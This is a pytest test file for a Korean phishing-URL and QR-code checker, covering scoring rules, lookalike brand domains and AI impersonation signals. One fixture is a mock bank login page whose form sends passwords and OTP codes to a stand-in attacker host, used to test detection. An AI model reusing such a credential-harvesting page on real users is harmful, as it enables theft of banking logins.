"""검사 로직 단위 테스트 (네트워크 사용 안 함).  실행: .venv\\Scripts\\python -m pytest"""
import cv2
import numpy as np

from app.analyzer import ai_signal, analyze, official_mismatch_signal, url_structure_signals
from app.brand import brands_in_text, find_brand, find_lookalike
from app.page import extract
from app.qr_decode import decode_image
from app.scoring import make_signal, score


# ---------- 점수 계산 ----------
def test_weak_signals_only_reach_caution_at_most():
    weak = [make_signal(s, "") for s in ("http", "long_url", "many_subdomains", "encoded_chars", "at_symbol", "punycode",
                                            "suspicious_tld", "form_posts_elsewhere", "hosting_platform")]
    r = score(weak)
    assert r["breakdown"]["weak"] == r["breakdown"]["weak_cap"]  # 상한 적용
    assert r["verdict"] == "caution"


def test_confirmed_signal_is_danger_even_with_safe_signals():
    r = score([make_signal("phishing_db", ""), make_signal("trusted_site", ""), make_signal("valid_cert", "")])
    assert r["verdict"] == "danger"


def test_combo_rule_http_with_sensitive_form():
    r = score([make_signal("http", ""), make_signal("sensitive_form", "")])
    assert any(x["id"] == "http_sensitive_form" for x in r["risk_reasons"])


def test_http_without_form_stays_weak():
    r = score([make_signal("http", "")])
    assert r["verdict"] == "safe"


def test_safe_signals_reduce_score():
    r = score([make_signal("brand_lookalike", ""), make_signal("valid_cert", "")])
    assert r["score"] == 35 - 5


# ---------- URL 구조 ----------
def test_url_structure_signals():
    ids = {s["id"] for s in url_structure_signals("http://user@login.secure.verify.account.example.xyz/a?" + "&".join(f"p{i}=1" for i in range(8)))}
    assert {"at_symbol", "many_subdomains", "many_params", "suspicious_tld"} <= ids


# ---------- 브랜드 유사 도메인 ----------
def test_lookalike_typo():
    assert find_lookalike("navver.com")["brand"]["id"] == "naver"
    assert find_lookalike("www.kbstar-login.xyz")["brand"]["id"] == "kbstar"
    assert find_lookalike("naver.com.secure-check.top")["brand"]["id"] == "naver"


def test_official_domain_is_not_lookalike():
    assert find_lookalike("nid.naver.com") is None
    assert find_lookalike("www.kbstar.com") is None
    assert find_lookalike("example.com") is None
    assert find_lookalike("contoso.sharepoint.com") is None  # 회사 쉐어포인트는 유사 도메인이 아님


# ---------- 브랜드 이름 매칭 (짧은 이름·일반 단어 오탐 방지) ----------
def test_brand_names_in_title():
    assert brands_in_text("다음 단계로 진행 - 토스트 주문") == []
    assert [b["id"] for b in brands_in_text("[우체국택배] 주소 확인")] == ["epost"]
    assert [b["id"] for b in brands_in_text("토스 로그인")] == ["toss"]


def test_find_brand_from_ai_name():
    assert find_brand("Groups Inc") is None  # 'ups' 가 들어 있어도 UPS 아님
    assert find_brand("KB국민은행")["id"] == "kbstar"
    assert find_brand("Microsoft 365")["id"] == "microsoft"


# ---------- 페이지 추출 ----------
LOGIN_HTML = """<html><head><title>KB국민은행 인터넷뱅킹</title></head><body>
<form action="https://collect.evil.top/send.php"><input name="userid"><input type="password" name="pw">
<input name="otp" placeholder="OTP 인증번호"></form><img src="/img/kb_logo.png" alt="KB국민은행"></body></html>"""


def test_extract_sensitive_fields_and_external_action():
    page = extract(LOGIN_HTML, "https://kb-secure.example.com/login")
    assert set(page["sensitive_info"]) == {"비밀번호", "인증번호/OTP"}
    assert page["external_form_domains"] == ["evil.top"]
    assert page["title"] == "KB국민은행 인터넷뱅킹"


# ---------- 분석 파이프라인 (저장본 형식) ----------
def fake_snapshot(url, html, created="2026-11-01T00:00:00Z"):
    return {
        "url": url, "collected_at": "2026-11-04T00:00:00+00:00", "source": "test", "label": None, "html": html,
        "trace": {"input_url": url, "chain": [{"url": url, "status": 200}], "final_url": url, "status": 200,
                  "headers": {}, "content_type": "text/html", "is_download": False, "html_truncated": False, "error": None},
        "domain": {"checked": True, "domain": "", "created": created, "error": None},
        "cert": {"checked": False, "valid": None, "kind": None, "error": "https 아님"},
        "safe_browsing": {"checked": True, "matches": [], "error": None},
        "phish_feed": {"checked": True, "matches": [], "error": None},
    }


def test_analyze_phishing_like_page_is_danger():
    r = analyze(fake_snapshot("http://kbstar-login.xyz/", LOGIN_HTML), use_ai=False)
    ids = {x["id"] for x in r["risk_reasons"]}
    assert {"new_domain", "brand_lookalike", "brand_form_mismatch", "http_sensitive_form"} <= ids
    assert r["verdict"] == "danger"
    assert r["notices"] == []  # http는 점수 신호로만 표시 (주의사항 중복 없음)


def test_analyze_download_is_strong_signal():
    # 도메인 나이를 모르는 곳의 apk는 단독으로 '경고' (40점)
    snap = fake_snapshot("https://dl.apkfiles-test.net/app.apk", "", created=None)
    snap["trace"]["is_download"] = True
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "caution"
    assert [x["id"] for x in r["risk_reasons"]] == ["download"]
    assert r["notices"] == []
    assert r["summary"] == "앱 설치 경고"

    # 강한 신호(IP 주소 접속)와 겹치면 '위험' (40 + 35 + http 8)
    snap = fake_snapshot("http://123.45.67.89/app.apk", "", created=None)
    snap["trace"]["is_download"] = True
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "danger" and r["summary"] == "앱 설치 위험"

    # 오래된 도메인이어도 감점이 없으므로 정상 인증서만 빼고 40 - 5 = 35 → '경고'
    snap = fake_snapshot("https://dl.apkfiles-test.net/app.apk", "", created="2010-01-01T00:00:00Z")
    snap["trace"]["is_download"] = True
    snap["cert"] = {"checked": True, "valid": True, "kind": None, "error": None}
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "caution" and r["top_rule"]["id"] == "app_install"

    # 신뢰 사이트(example.org)의 실행 파일은 점수상 안전이지만 설치 안내는 보여 준다
    snap = fake_snapshot("https://files.example.org/app.apk", "", created="2010-01-01T00:00:00Z")
    snap["trace"]["is_download"] = True
    snap["cert"] = {"checked": True, "valid": True, "kind": None, "error": None}
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "safe" and r["top_rule"]["id"] == "app_install" and "설치" in r["action"]


def test_hosting_alone_is_safe_but_sensitive_form_combo_raises():
    assert score([make_signal("hosting_platform", "")])["verdict"] == "safe"
    r = score([make_signal("hosting_platform", ""), make_signal("sensitive_form", "")])
    assert r["verdict"] == "caution" and r["score"] == 10 + 35


def test_ai_impersonation_alone_is_caution():
    assert score([make_signal("ai_impersonation", "")])["verdict"] == "caution"


def test_new_domain_alone_is_safe_but_combo_raises():
    assert score([make_signal("new_domain", "")])["verdict"] == "safe"
    r = score([make_signal("new_domain", ""), make_signal("brand_lookalike", "")])
    assert r["verdict"] == "danger" and r["score"] == 10 + 35 + 35
    r = score([make_signal("new_domain", ""), make_signal("shortener_cross_domain", "")])
    assert r["verdict"] == "danger" and r["score"] == 10 + 20 + 35


def test_malware_db_escalates_to_danger():
    snap = fake_snapshot("https://example.org/", "<title>hi</title>", created="2010-01-01T00:00:00Z")
    snap["safe_browsing"]["matches"] = [{"url": "https://example.org/", "threat_type": "MALWARE"}]
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "danger"
    # 피싱 판정과 문구는 악성코드와 섞이지 않아야 한다.
    assert r["phishing_verdict"] == "safe"
    assert r["headline"]["kind"] == "악성코드"
    assert "피싱 사이트일 가능성" not in r["headline"]["message"]
    assert all(x["id"] != "malware_db" for x in r["risk_reasons"])


# ---------- AI 결과 반영 ----------
def test_ai_impersonation_signal():
    ai = {"claimed_service": "국민은행", "page_purpose": "로그인", "requested_info": ["비밀번호", "인증번호/OTP"],
          "official_domain_guess": "kbstar.com", "confidence": 0.9, "reason": ""}
    sig, _ = ai_signal(ai, "kb-secure.example.com")
    assert sig["id"] == "ai_impersonation"
    assert ai_signal(ai, "obank.kbstar.com")[0] is None  # 공식 도메인이면 신호 없음
    # 목록에 있는 브랜드는 AI가 '운영 주체 도메인'이라고 해도 공식 목록으로만 판단한다.
    assert ai_signal({**ai, "domain_matches_service": True}, "kb-secure.example.com")[0]["id"] == "ai_impersonation"


def test_ai_unknown_brand_owned_domain_is_not_impersonation():
    # 브랜드 목록에 없는 회사가 대표 도메인이 아닌 자기 도메인(테스트 사이트 등)을 쓰는 경우
    ai = {"claimed_service": "Acunetix", "page_purpose": "취약점 테스트용 로그인 페이지", "requested_info": ["비밀번호"],
          "official_domain_guess": "acunetix.com", "domain_matches_service": True, "confidence": 1.0, "reason": ""}
    assert ai_signal(ai, "testaspnet.vulnweb.com")[0] is None
    assert ai_signal({**ai, "domain_matches_service": False}, "testaspnet.vulnweb.com")[0]["id"] == "ai_impersonation"
    # AI가 판단하지 못하면(null) 약한 신호로만
    assert ai_signal({**ai, "domain_matches_service": None}, "testaspnet.vulnweb.com")[0]["id"] == "ai_brand_claim"


# ---------- QR 해독 ----------
def test_qr_decode_roundtrip():
    qr = cv2.QRCodeEncoder.create().encode("https://example.com/pay")
    qr = cv2.resize(qr, None, fx=8, fy=8, interpolation=cv2.INTER_NEAREST)
    qr = cv2.copyMakeBorder(qr, 40, 40, 40, 40, cv2.BORDER_CONSTANT, value=255)
    ok, png = cv2.imencode(".png", qr)
    assert decode_image(png.tobytes()) == ["https://example.com/pay"]


# ---------- 판정 위계 (config/rules_hierarchy.json) ----------
from app import hierarchy  # noqa: E402


def test_every_signal_is_mapped_to_one_principle():
    assert hierarchy.mapping_problems() == []


def test_hierarchy_top_is_crime_type():
    r = analyze(fake_snapshot("http://kbstar-login.xyz/", LOGIN_HTML), use_ai=False)
    assert r["crime_type"]["id"] == "phishing"
    # 위험 근거 중 영향이 가장 큰 것이 속한 수칙이 대표 수칙
    assert r["top_rule"]["id"] == "personal_info"  # brand_form_mismatch(40점)
    cats = {c["id"]: c for c in r["report"]}
    checks = {k["id"]: k for c in r["report"] for s in c["sections"] for k in s["checks"]}
    # 대분류: 짧은 이름, 하위 항목 중 가장 나쁜 결과
    assert cats["official_address"]["short"] == "주소 확인"
    assert cats["official_address"]["status"] == "danger" and cats["personal_info"]["status"] == "danger"
    # AI 분석의 맥락 비교는 안내문 사진이 없으면(링크 직접 입력) 해당 없음, QR 출처 대분류는 없어짐(11/23)
    assert cats["app_install"]["status"] == "safe" and "qr_source" not in cats
    assert cats["ai_analysis"]["status"] == "na"  # AI 끔 + 사진 없음 → 실패가 아니라 해당 없음
    assert checks["context"]["status"] == "na" and "사진 없음" in checks["context"]["summary"]
    # 검사 항목: 걸린 신호는 위험/경고, 검사했는데 없으면 안전, 검사를 못 하면 해당 없음
    assert checks["brand_lookalike"]["status"] == "danger"
    assert checks["tld"]["status"] == "caution"
    assert checks["ip_host"]["status"] == "safe"
    assert checks["shortener"]["status"] == "na"
    assert checks["ai_impersonation"]["status"] == "na" and checks["ai_impersonation"]["summary"] == "AI 분석 꺼짐"
    assert checks["cert"]["status"] == "na"  # http라 해당 없음
    # http 는 점수 신호로 한 번만 나오고, 조합 규칙은 원래 신호의 검사 항목 안에 들어간다
    assert [i["id"] for i in checks["https"]["items"]] == ["http", "http_sensitive_form"]
    assert [i["id"] for i in checks["domain_age"]["items"]] == ["new_domain", "new_domain_brand"]
    assert "http_form" not in checks and "new_domain_brand" not in checks
    assert r["risk_display"]["value"] == 100 and r["score"] == 100  # 총점은 100점에서 자른다


def test_verdict_label_caution_is_warning():
    r = score([make_signal("brand_lookalike", "")])
    assert r["verdict"] == "caution"
    from app.scoring import VERDICT_LABEL
    assert VERDICT_LABEL["caution"] == "경고"


def test_hierarchy_download_and_malware():
    snap = fake_snapshot("https://dl.apkfiles-test.net/app.apk", "", created=None)
    snap["trace"]["is_download"] = True
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "caution" and r["top_rule"]["id"] == "app_install"
    assert "설치" in r["action"]

    snap = fake_snapshot("https://example.org/", "<title>hi</title>", created="2010-01-01T00:00:00Z")
    snap["safe_browsing"]["matches"] = [{"url": "https://example.org/", "threat_type": "MALWARE"}]
    r = analyze(snap, use_ai=False)
    assert r["top_rule"]["id"] == "app_install"


def test_hierarchy_safe_has_no_top_rule():
    snap = fake_snapshot("https://example.org/", "<title>hi</title>", created="2010-01-01T00:00:00Z")
    snap["cert"] = {"checked": True, "valid": True, "kind": None, "error": None}
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "safe" and r["top_rule"] is None
    safe = next(c for c in r["report"] if c["id"] == "safe_evidence")
    found = {k["id"] for s in safe["sections"] for k in s["checks"] if k["status"] == "safe"}
    assert found >= {"valid_cert"}
    assert r["risk_display"]["value"] == r["score"]


# ---------- AI URL 캐시 (네트워크 사용 안 함) ----------
def test_ai_url_cache_returns_same_result(tmp_path, monkeypatch):
    import json
    import time
    from app import ai_judge, config
    monkeypatch.setattr(config, "DATA_DIR", tmp_path)
    model = config.settings()["ai"]["model"]
    result = {"claimed_service": None, "page_purpose": "테스트", "requested_info": [], "official_domain_guess": None,
              "domain_matches_service": None, "confidence": 0.1, "reason": ""}
    ai_judge._write_url_cache("https://example.net/a", model, result)
    # 페이지 내용이 달라도 같은 URL이면 저장된 결과를 그대로 쓴다 (API 호출 없음)
    r = ai_judge.judge_page({"title": "바뀐 내용"}, "example.net", url="https://example.net/a")
    assert r["status"] == "ok" and r["cached"] and r["result"] == result
    # 유효 시간이 지나면 쓰지 않는다
    path = ai_judge._url_cache_path("https://example.net/a", model)
    saved = json.loads(path.read_text(encoding="utf-8"))
    saved["saved_at"] = time.time() - 10 * 24 * 3600
    path.write_text(json.dumps(saved), encoding="utf-8")
    assert ai_judge._read_url_cache("https://example.net/a", model) is None


# ---------- 중복 묶음: 규칙·AI가 같은 사칭을 함께 잡으면 점수는 한 번만 ----------
def test_impersonation_overlap_counts_once():
    r = score([make_signal("brand_form_mismatch", "규칙"), make_signal("ai_impersonation", "AI")])
    assert r["score"] == 40
    pts = {s["id"]: s["points"] for s in r["risk_reasons"]}
    assert sorted(pts.values()) == [0, 40]
    # 하나만 걸리면 그대로 반영
    assert score([make_signal("brand_form_mismatch", "")])["score"] == 40


def test_ai_principle_is_separate_category():
    from app import hierarchy
    ids = [p["id"] for p in hierarchy.crime_type()["principles"]]
    assert ids[0] == "ai_analysis"
    assert hierarchy.mapping_problems() == []


def test_ai_brand_mismatch_when_ai_is_sure():
    # 민감 정보 요구는 없지만 AI가 '운영 주체 아님'을 확신 → 강한 신호 35점(정상 인증서 −5를 받아도 단독 경고)
    ai = {"claimed_service": "Ledger", "page_purpose": "지갑 업데이트 안내", "requested_info": [],
          "official_domain_guess": "ledger.com", "domain_matches_service": False, "confidence": 0.9, "reason": ""}
    sig, _ = ai_signal(ai, "ledger-update.example.net")
    assert sig["id"] == "ai_brand_mismatch"
    assert score([sig])["verdict"] == "caution" and score([sig])["score"] == 30  # 35점이지만 AI 상한 30점
    # AI 확신이 부족하거나 운영 주체 여부를 모르면 약한 신호(10점)로만
    assert ai_signal({**ai, "confidence": 0.7}, "ledger-update.example.net")[0]["id"] == "ai_brand_claim"
    assert ai_signal({**ai, "domain_matches_service": None}, "ledger-update.example.net")[0]["id"] == "ai_brand_claim"
    # 정상 인증서 −5는 상한 적용 전에 빼므로 30점 '경고'가 유지된다. (12/3 재측정에서 25점 '확인 권장'으로 떨어져 피싱 16건을 놓치던 것을 수정)
    assert score([sig, make_signal("valid_cert", "")])["score"] == 30
    # 무료 호스팅과 겹치면 10 + 30 = 40 → 경고 (위험은 아님)
    r = score([make_signal("hosting_platform", ""), sig])
    assert r["verdict"] == "caution" and r["score"] == 40


def test_safe_levels_split_display_only():
    from app.analyzer import safe_level, headline
    th = {"check": 15, "caution": 30, "danger": 60}
    assert [safe_level(s, th) for s in (0, 1, 14, 15, 29)] == ["none", "minor", "minor", "check", "check"]
    assert headline("safe", False, 0, level="check")["message"].startswith("피싱 근거는 부족")
    # 판정 자체는 '안전'으로 유지되고 화면 라벨만 바뀐다
    snap = fake_snapshot("https://example.org/", "<title>hi</title>", created="2010-01-01T00:00:00Z")
    snap["cert"] = {"checked": True, "valid": True, "kind": None, "error": None}
    r = analyze(snap, use_ai=False)
    assert r["verdict"] == "safe" and r["safe_level"] == "none" and r["verdict_label"] == "정황 없음"


# ---------- AI 상한: AI는 보조 도구 (12/1) ----------
def test_ai_signals_are_capped():
    from app import config
    cap = config.scoring()["ai_cap"]
    ai = [make_signal("ai_impersonation", ""), make_signal("ai_context_unclear", ""), make_signal("qr_sticker", "")]
    r = score(ai)
    assert r["score"] == cap and r["breakdown"]["ai_raw"] == 40 + 10 + 15 and r["verdict"] == "caution"  # AI 단독은 최대 경고
    # 규칙 근거가 함께 있으면 위험까지 갈 수 있다. 규칙 신호는 상한 없이 그대로 더한다.
    r = score(ai + [make_signal("brand_lookalike", "")])
    assert r["score"] == cap + 35 and r["verdict"] == "danger"
    # 규칙과 AI가 같은 사칭을 함께 잡으면 규칙 점수(40)를 남긴다. (AI 상한에 깎이지 않게)
    r = score([make_signal("brand_form_mismatch", ""), make_signal("ai_impersonation", "")])
    assert r["score"] == 40 and r["breakdown"]["ai"] == 0
    # 안전 신호 감점은 상한 적용 전에 뺀다. AI 단독으로 상한을 넘게 잡았으면 인증서 감점이 있어도 '경고'가 유지된다. (12/3 측정에서 25점 '안전'이 되던 문제)
    r = score([make_signal("ai_brand_mismatch", ""), make_signal("valid_cert", "")])
    assert r["score"] == cap and r["verdict"] == "caution"
    # AI 합계가 상한보다 낮으면 감점이 그대로 반영된다.
    r = score([make_signal("ai_brand_claim", ""), make_signal("valid_cert", "")])
    assert r["score"] == 10 - 5 and r["verdict"] == "safe"
    # 규칙 점수가 있으면 감점은 규칙 점수에서 먼저 빠진다. (기존과 같은 합계)
    r = score(ai + [make_signal("brand_lookalike", ""), make_signal("valid_cert", "")])
    assert r["score"] == cap + 35 - 5


# ---------- 공식 주소 대조 (킬 스위치, 12/4) ----------
def _official(ai, host):
    sig, _ = ai_signal(ai, host)
    return sig, official_mismatch_signal(ai, host, sig)


def test_official_mismatch_kill_switch(monkeypatch):
    from app import config
    monkeypatch.setattr(config, "whitelist", lambda: frozenset({"netflix.com"}))
    ai = {"claimed_service": "Netflix", "page_purpose": "로그인", "requested_info": ["아이디/이메일", "비밀번호"],
          "official_domain_guess": "netflix.com", "domain_matches_service": False, "confidence": 0.95, "reason": ""}
    # AI가 사칭을 확신 + 공식 주소(netflix.com)가 신뢰 사이트 목록에 있음 → 킬 스위치. 인증서·점수와 관계없이 '위험'
    sig, kill = _official(ai, "marketmaestroovip.in")
    assert sig["id"] == "ai_impersonation" and kill["id"] == "ai_official_mismatch" and kill["tier"] == "confirmed"
    assert "netflix.com" in kill["detail"] and "marketmaestroovip.in" in kill["detail"]
    r = score([sig, kill, make_signal("valid_cert", "")])
    assert r["verdict"] == "danger" and r["score"] == 30  # 점수는 AI 상한 그대로, 판정만 위험
    # 민감 정보 요구가 없어도(운영 주체 아님, 강한 신호) 발동한다 (A안)
    sig, kill = _official({**ai, "requested_info": []}, "marketmaestroovip.in")
    assert sig["id"] == "ai_brand_mismatch" and kill["id"] == "ai_official_mismatch"
    # (12/7) 회사가 따로 쓰는 진짜 주소로 보이면(own_site) 발동하지 않는다
    assert official_mismatch_signal({**ai, "requested_info": []}, "marketmaestroovip.in", sig, own_site=True) is None
    # 공식 주소가 목록에 없으면(AI가 지어낸 주소일 수 있음) 발동하지 않고 점수로만 반영
    sig, kill = _official({**ai, "claimed_service": "Tiny Shop", "official_domain_guess": "tinyshop-official.com"}, "tiny-deals.net")
    assert sig is not None and kill is None
    # AI 확신이 부족해 약한 신호(ai_brand_claim)로만 잡힌 경우는 발동하지 않는다
    sig, kill = _official({**ai, "requested_info": [], "confidence": 0.7}, "marketmaestroovip.in")
    assert sig["id"] == "ai_brand_claim" and kill is None
    # 실제 주소가 공식 주소면 사칭 신호 자체가 없다
    assert _official(ai, "www.netflix.com") == (None, None)
    # 설정으로 끌 수 있다
    cfg = config.settings()
    monkeypatch.setattr(config, "settings", lambda: {**cfg, "ai": {**cfg["ai"], "official_address_check": False}})
    sig, kill = _official(ai, "marketmaestroovip.in")
    assert sig is not None and kill is None


def test_official_mismatch_uses_brand_list():
    # 브랜드 목록에 있는 서비스는 목록의 공식 주소로 확인한다. (신뢰 사이트 목록에 없어도 됨)
    ai = {"claimed_service": "국민은행", "page_purpose": "인터넷뱅킹 로그인", "requested_info": ["비밀번호"],
          "official_domain_guess": "kbstar.com", "domain_matches_service": False, "confidence": 0.9, "reason": ""}
    sig, kill = _official(ai, "kbstar-login.example.net")
    assert sig["id"] == "ai_impersonation" and kill["id"] == "ai_official_mismatch" and "브랜드 목록" in kill["detail"]
    # 브랜드 목록과 AI 판단이 엇갈리면(AI는 운영 주체의 도메인이라고 봄) 킬 스위치는 쓰지 않는다
    sig, kill = _official({**ai, "domain_matches_service": True}, "kbstar-login.example.net")
    assert sig is not None and kill is None


def test_official_mismatch_second_step_direct_check(monkeypatch, tmp_path):
    # 2차 확인: 공식 주소가 목록에 없으면 서버가 직접 확인한다. (도메인 등록일 → 안 되면 접속해 제목 확인)
    from app import config, fetcher, lookups, official_check
    from conftest import REAL_VERIFY
    monkeypatch.setattr(config, "DATA_DIR", tmp_path)
    monkeypatch.setattr(config, "whitelist", lambda: frozenset())
    monkeypatch.setattr(official_check, "verify", REAL_VERIFY)
    calls = []

    def fake_lookup(domain):
        calls.append(domain)
        created = {"oldwallet.com": "2015-01-01T00:00:00Z", "newwallet.com": "2026-11-20T00:00:00Z"}.get(domain)
        return {"checked": bool(created), "domain": domain, "created": created, "error": None if created else "등록 정보 없음"}
    monkeypatch.setattr(lookups, "lookup_domain", fake_lookup)
    pages = {"https://noage-bank.ch": "<title>NoAge Bank Schweiz</title>", "https://parked.im": "<title>Domain for sale</title>"}
    monkeypatch.setattr(fetcher, "fetch", lambda url: {"status": 200 if url in pages else 403, "error": None,
                                                       "html": pages.get(url, ""), "final_url": url})
    ai = {"claimed_service": "Old Wallet", "page_purpose": "지갑 복구", "requested_info": [],
          "official_domain_guess": "oldwallet.com", "domain_matches_service": False, "confidence": 0.9, "reason": ""}
    # 등록된 지 1년 이상인 도메인 → 실제 사이트가 따로 있다고 보고 킬 스위치
    sig, kill = _official(ai, "old-wallet-restore.net")
    assert kill["id"] == "ai_official_mismatch" and "직접 확인" in kill["detail"] and "oldwallet.com" in kill["detail"]
    # 확인된 결과는 저장해 다시 쓴다 (다시 조회하지 않음)
    _official(ai, "old-wallet-restore.net")
    assert calls == ["oldwallet.com"]
    # 등록된 지 얼마 안 된 도메인은 공식 주소로 보지 않는다
    assert _official({**ai, "claimed_service": "New Wallet", "official_domain_guess": "newwallet.com"}, "x-wallet.net")[1] is None
    # 등록일을 알 수 없으면 접속해 제목에 서비스 이름이 있는지 본다
    sig, kill = _official({**ai, "claimed_service": "NoAge Bank", "official_domain_guess": "noage-bank.ch"}, "noage-login.net")
    assert kill is not None and "운영 중" in kill["detail"]
    # 제목이 다르거나(주차된 도메인) 접속이 막히면(403) 확인 안 됨 → 킬 스위치 없이 기존 점수로만
    assert _official({**ai, "claimed_service": "Parked Pay", "official_domain_guess": "parked.im"}, "parked-pay.net")[1] is None
    assert _official({**ai, "claimed_service": "Blocked Co", "official_domain_guess": "blocked.im"}, "blocked-co.net")[1] is None
    # 조회 중 오류가 나도 분석은 계속된다
    monkeypatch.setattr(lookups, "lookup_domain", lambda d: 1 / 0)
    sig, kill = _official({**ai, "claimed_service": "Err Co", "official_domain_guess": "errco.com"}, "err-co.net")
    assert sig is not None and kill is None
    # 설정으로 2차 확인만 끌 수 있다
    cfg = config.settings()
    monkeypatch.setattr(config, "settings", lambda: {**cfg, "ai": {**cfg["ai"], "official_lookup": {"enabled": False}}})
    monkeypatch.setattr(lookups, "lookup_domain", fake_lookup)
    assert _official({**ai, "claimed_service": "Other Wallet", "official_domain_guess": "oldwallet.com"}, "other.net")[1] is None


def test_official_mismatch_shows_in_result(monkeypatch):
    from app import analyzer, hierarchy
    assert hierarchy.mapping_problems() == []
    ks = analyzer.kill_switches([make_signal("ai_official_mismatch", "")], [])
    assert [k["id"] for k in ks] == ["ai_official_mismatch"] and "공식" in ks[0]["title"]


def test_total_score_is_clipped_at_100():
    r = score([make_signal(s, "") for s in ("brand_lookalike", "ip_host", "download", "brand_form_mismatch")])
    assert r["score"] == 100 and r["verdict"] == "danger"


def test_agreement_between_rules_and_ai():
    from app.analyzer import agreement
    rule, ai = make_signal("brand_lookalike", ""), make_signal("ai_impersonation", "")
    weak = make_signal("long_url", "")
    assert agreement([rule, ai], True)["state"] == "both"
    assert agreement([rule], True)["state"] == "rule_only"       # 규칙 위험·AI 안전 → 'AI 의견 불일치'
    assert agreement([weak, ai], True)["state"] == "ai_only"     # 규칙은 경고 미만·AI만 발견
    assert agreement([weak], True)["state"] == "none"
    assert agreement([rule], False)["state"] == "not_run"


def test_non_web_qr_gets_guidance_not_error():
    import pytest
    from app.urls import NOT_WEB_MESSAGE, InvalidUrl, normalize_input
    for text in ("intent://scan/#Intent;scheme=zxing;end", "market://details?id=x", "smsto:01012345678:hi",
                 "WIFI:S:cafe;T:WPA;P:1234;;", "tel:0212345678", "BEGIN:VCARD"):
        with pytest.raises(InvalidUrl) as e:
            normalize_input(text)
        assert str(e.value) == NOT_WEB_MESSAGE and "검사 대상이 아니" in NOT_WEB_MESSAGE
    assert normalize_input("naver.com") == "https://naver.com"
    assert normalize_input("localhost:8000/a") == "https://localhost:8000/a"


def _poster_with_qrs(width, height, placements):
    """흰 포스터 사진에 (내용, 한 변 길이 px, x, y) 로 QR을 그려 넣는다."""
    img = np.full((height, width), 235, np.uint8)
    for text, side, x, y in placements:
        qr = cv2.copyMakeBorder(cv2.QRCodeEncoder.create().encode(text), 4, 4, 4, 4, cv2.BORDER_CONSTANT, value=255)
        img[y:y + side, x:x + side] = cv2.resize(qr, (side, side), interpolation=cv2.INTER_NEAREST)
    return cv2.imencode(".jpg", img, [cv2.IMWRITE_JPEG_QUALITY, 85])[1].tobytes()


def test_qr_decode_small_qr_in_large_photo():
    # 홍보물 사진: 큰 사진(3000×4000) 안에 QR이 가로의 5%(150px)만 차지해도 읽어야 한다.
    url = "https://example.com/event/apply"
    assert decode_image(_poster_with_qrs(3000, 4000, [(url, 150, 1900, 2900)])) == [url]


def test_qr_decode_multiple_qrs_largest_first():
    # QR이 여러 개면 모두 돌려주고, 사진에서 큰 것부터 나온다.
    big, small = "https://example.com/big", "https://example.com/small"
    assert decode_image(_poster_with_qrs(1600, 1200, [(small, 150, 100, 100), (big, 400, 900, 500)])) == [big, small]


def test_company_side_domain_is_not_kill_switch(monkeypatch):
    """회사가 교육·행사용으로 따로 쓰는 진짜 주소의 안내 페이지는 킬 스위치가 아니라 점수로만 반영한다. (12/7 오탐: ssra.kr)
    조건: 입력받는 정보가 전혀 없음 + 만든 지 1년 넘은 자체 도메인. 하나라도 어긋나면 그대로 킬 스위치."""
    from app import ai_judge, config
    monkeypatch.setattr(config, "whitelist", lambda: frozenset({"skshieldus.com"}))
    ai = {"claimed_service": "SK쉴더스 루키즈", "page_purpose": "교육과정 안내", "requested_info": [],
          "official_domain_guess": "skshieldus.com", "domain_matches_service": False, "confidence": 0.9, "reason": ""}
    monkeypatch.setattr(ai_judge, "judge_page", lambda *a, **k: {"status": "ok", "model": "test", "result": ai})
    info = "<html><title>SK쉴더스 루키즈</title><body>교육과정 안내</body></html>"

    def kills(url, html, created):
        r = analyze(fake_snapshot(url, html, created=created), use_db=False, use_whitelist=False)
        return [k["id"] for k in r["kill_switches"]], [x["id"] for x in r["risk_reasons"]]
    assert kills("https://ssra.kr/", info, "2023-05-07T00:00:00Z") == ([], ["ai_brand_mismatch"])
    # 새로 만든 도메인이면 그대로 킬 스위치
    assert kills("https://ssra.kr/", info, None)[0] == ["ai_official_mismatch"]
    # 입력란이 있으면 그대로 킬 스위치
    form = info.replace("교육과정 안내", '<form><input name="email" placeholder="이메일"></form>')
    assert kills("https://ssra.kr/", form, "2023-05-07T00:00:00Z")[0] == ["ai_official_mismatch"]
    # 무료 호스팅 주소면 그대로 킬 스위치
    assert kills("https://ssra.pages.dev/", info, "2015-01-01T00:00:00Z")[0] == ["ai_official_mismatch"]
